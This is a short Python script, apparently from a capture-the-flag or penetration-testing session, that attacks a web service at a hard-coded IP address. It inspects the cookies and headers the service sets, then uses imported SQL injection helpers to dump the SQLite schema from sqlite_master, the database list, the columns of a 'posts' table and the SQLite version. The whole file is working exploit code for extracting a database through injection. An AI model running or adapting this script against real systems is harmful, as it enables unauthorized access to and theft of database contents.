# -*- coding: utf-8 -*-
"""Session / cookie behaviour + full sqlite_master dump."""
import json, re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
import sys
sys.path.insert(0, ".")
from sq import blob, scalar, union  # noqa

S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})
r = S.get(BASE + "/", timeout=20)
print("=== / set-cookie:", r.headers.get("Set-Cookie"))
print("=== cookies:", S.cookies.get_dict())
print("=== all headers:")
for k, v in r.headers.items():
    print("   ", k, "=", v)

print()
print("=== /login headers")
r2 = requests.get(BASE + "/login", timeout=20)
print("Set-Cookie:", r2.headers.get("Set-Cookie"))

print()
print("=== sqlite_master full")
for i in range(0, 12):
    t = scalar("(select type||'|'||name||'|'||coalesce(sql,0x2d) from sqlite_master limit 1 offset %d)" % i)
    if not t:
        break
    print(i, t)

print()
print("=== database_list / other pragmas")
for q in ["(select group_concat(name) from pragma_database_list)",
          "(select group_concat(name,0x2c) from pragma_table_info(0x706f737473))",
          "(select sqlite_version())"]:
    print(q, "->", scalar(q))
